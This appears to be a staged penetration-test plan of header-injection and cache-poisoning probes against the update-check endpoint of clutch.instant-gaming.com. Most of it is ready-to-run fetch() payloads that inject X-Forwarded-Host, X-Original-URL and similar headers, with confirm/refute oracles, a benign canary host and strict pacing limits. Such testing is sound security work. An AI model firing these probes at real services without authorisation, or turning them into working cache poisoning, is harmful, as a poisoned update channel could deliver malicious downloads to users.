# Staged — class header-crlf-cache (clutch.instant-gaming.com) — 2026-12-15

DESK-STAGED. Operator fires MANUALLY in the built-in browser pane (logged-out, isolated),
one in-page `fetch()` per step, `credentials:'omit'`, **>= 2.5 s apart, single-shot, STOP on 429**.
Benign marker only: `cc-canary-7f3a2.example` (non-resolving placeholder host — change the label
if it ever resolves). No alert/confirm/prompt, no real external host, no exfil, no write.

TOOLING FLOOR: `fetch` cannot set Host / Referer / Origin / Cookie / Via (forbidden header names),
so Host-routing + Referer injection are UNFIREABLE here (recorded as unfired_precondition, not probes).

Body-diff rule: a reflected/overridden header only "fires" if it produces a BODY delta vs baseline,
not merely a status change.

---

## Baseline B0 (no injected header) — capture first, compare everything to this
```js
await (await fetch('https://clutch.instant-gaming.com/v1/updates/check?version=1.0.0&platform=windows&channel=stable',{credentials:'omit'})).text()
// expect 200; body contains absolute self-URL  artifact.url = https://clutch.instant-gaming.com/v1/updates/artifacts/<sha256>
```

## hdr-01  X-Forwarded-Host  (host reflection -> cache-poisoning primitive)
```js
await (await fetch('https://clutch.instant-gaming.com/v1/updates/check?version=1.0.0&platform=windows&channel=stable',{credentials:'omit',headers:{'X-Forwarded-Host':'cc-canary-7f3a2.example'}})).text()
```
ORACLE confirm: artifact.url (or any absolute URL in body) host becomes `cc-canary-7f3a2.example`.
ORACLE refute: body byte-identical to B0 (host stays clutch.instant-gaming.com).
STOP on first observation. If CONFIRMED -> rung-2 (cache).

### hdr-01 rung-2 (ONLY if hdr-01 reflected): is the poisoned body cached + served clean?
```js
r=await fetch('https://clutch.instant-gaming.com/v1/updates/check?version=1.0.0&platform=windows&channel=stable',{credentials:'omit'}); console.log(r.headers.get('cf-cache-status'),r.headers.get('cache-control')); await r.text()
```
ORACLE: cf-cache-status HIT **and** canary host present in this clean (header-less) response = cache poisoning confirmed. STOP.

## hdr-02  X-Forwarded-Proto / X-Forwarded-Scheme  (scheme reflection)
```js
await (await fetch('https://clutch.instant-gaming.com/v1/updates/check?version=1.0.0&platform=windows&channel=stable',{credentials:'omit',headers:{'X-Forwarded-Proto':'http'}})).text()
```
ORACLE confirm: absolute URL scheme flips https->http in body. Refute: unchanged.

## hdr-03  X-Host  (alt host-key header)
```js
await (await fetch('https://clutch.instant-gaming.com/v1/updates/check?version=1.0.0&platform=windows&channel=stable',{credentials:'omit',headers:{'X-Host':'cc-canary-7f3a2.example'}})).text()
```
ORACLE confirm: body host becomes canary. Refute: unchanged.

## hdr-04  X-Original-URL  (path override)
```js
await (await fetch('https://clutch.instant-gaming.com/v1/__xo_probe',{credentials:'omit',headers:{'X-Original-URL':'/v1/auth/providers'}})).text()
```
Baseline for this: GET /v1/__xo_probe with NO header -> 404 route-miss.
ORACLE confirm: body becomes the /v1/auth/providers JSON (providers array) = edge honored the override.
ORACLE refute: still 404 route-miss (Go stdlib net/http does not honor X-Original-URL).

## hdr-05  X-Rewrite-URL  (path override, distinct stack reason)
```js
await (await fetch('https://clutch.instant-gaming.com/v1/__xr_probe',{credentials:'omit',headers:{'X-Rewrite-URL':'/v1/auth/providers'}})).text()
```
ORACLE confirm/refute: same as hdr-04.

---
Pace >= 2.5s. Stop each probe on its first clean observation. Do not batch. Do not fan out to other endpoints.
